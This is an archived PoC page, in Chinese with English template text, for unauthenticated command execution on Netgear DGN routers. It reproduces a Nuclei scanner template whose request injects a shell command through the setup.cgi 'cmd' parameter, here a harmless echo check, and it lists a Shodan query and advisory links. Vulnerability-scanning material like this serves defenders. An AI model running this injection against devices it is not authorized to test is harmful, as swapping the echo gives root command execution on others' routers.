---
title: 'netgear-dgn-rce: Netgear DGN Devices - Command Execution'
cve: ''
severity: 高危
type: ''
vendor: netgear
product: Netgear DGN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/netgear/netgear-dgn-rce.yaml
biupoc_url: https://poc.biu.life/ti/uCTQy9JPUC5JoMD_62HdbPOvtR6MGPSh2zlLEGV0FJjq8I0pNC4LleUN204CCuFwebrDnnmdwtXzjKXGwVayWVFj2bDuuE-7Hdf9VA
references:
- https://www.tenable.com/plugins/nessus/104128
- https://kb.netgear.com/000037343/Security-Advisory-for-Remote-Command-Execution-and-CSRF-Vulnerabilities-on-DGN2200
- https://www.sonicwall.com/blog/attackers-actively-targeting-vulnerable-netgear-dgn-devices
- https://nvd.nist.gov/vuln/detail/CVE-2017-6334
- https://www.exploit-db.com/exploits/50099
- https://www.exploit-db.com/exploits/25978
- https://vulncheck.com/advisories/netgear-dgn
- https://cvefeed.io/vuln/detail/CVE-2024-12847
- https://seclists.org/bugtraq/2013/Jun/8
- https://www.rapid7.com/db/modules/exploit/linux/http/netgear_dgn1000_setup_unauth_exec/
- https://github.com/projectdiscovery/nuclei-templates
- https://www.sonicwall.com/blog/massive-iot-attack-targeting-unpatched-netgear-devices
---

# netgear-dgn-rce: Netgear DGN Devices - Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uCTQy9JPUC5JoMD_62HdbPOvtR6MGPSh2zlLEGV0FJjq8I0pNC4LleUN204CCuFwebrDnnmdwtXzjKXGwVayWVFj2bDuuE-7Hdf9VA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Netgear DGN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

This template checks for unauthenticated command execution vulnerability in Netgear DGN devices. Attackers can bypass authentication mechanisms and execute arbitrary commands with root privileges.

## PoC

```yaml
id: netgear-dgn-rce

info:
  name: Netgear DGN Devices - Command Execution
  author: 3th1c_yuk1
  severity: critical
  description: |
    This template checks for unauthenticated command execution vulnerability in Netgear DGN devices. Attackers can bypass authentication mechanisms and execute arbitrary commands with root privileges.
  reference:
    - https://www.crowdsec.net/blog/netgear-rce-and-how-vulnerabilities-persist-in-the-wild
    - https://github.com/rapid7/metasploit-framework/blob/master/documentation/modules/exploit/linux/http/netgear_dgn1000_setup_unauth_exec.md
  metadata:
    verified: true
    max-request: 1
    shodan-query: "NETGEAR DGN"
  tags: rce,netgear,dgn,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=echo%20{{randstr}}&curpath=/&currentsetting.htm=1"

    matchers:
      - type: dsl
        dsl:
          - "contains(body, '{{randstr}}')"
          - "!contains(body, 'echo {{randstr}}')"
          - "!contains(body, 'echo%20{{randstr}}')"
          - "contains(content_type, 'text/plain')"
          - "status_code== 200"
        condition: and
# digest: 4a0a00473045022056dbdd63148ec6acbc3dfa27e3ed58d29a5902009cb720b91275088ff7bcb9240221008b99dc01a0f848b26a0cee9db5ff0b493f899339614e755724d598ec92bbe608:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netgear-dgn-rce-netgear-dgn-devices-command-execution.yaml`](../../pocs/2025/2025_netgear-dgn-rce-netgear-dgn-devices-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/netgear/netgear-dgn-rce.yaml
- https://www.tenable.com/plugins/nessus/104128
- https://kb.netgear.com/000037343/Security-Advisory-for-Remote-Command-Execution-and-CSRF-Vulnerabilities-on-DGN2200
- https://www.sonicwall.com/blog/attackers-actively-targeting-vulnerable-netgear-dgn-devices
- https://nvd.nist.gov/vuln/detail/CVE-2017-6334
- https://www.exploit-db.com/exploits/50099
- https://www.exploit-db.com/exploits/25978
- https://vulncheck.com/advisories/netgear-dgn
- https://cvefeed.io/vuln/detail/CVE-2024-12847
- https://seclists.org/bugtraq/2013/Jun/8
- https://www.rapid7.com/db/modules/exploit/linux/http/netgear_dgn1000_setup_unauth_exec/
- https://github.com/projectdiscovery/nuclei-templates
- https://www.sonicwall.com/blog/massive-iot-attack-targeting-unpatched-netgear-devices
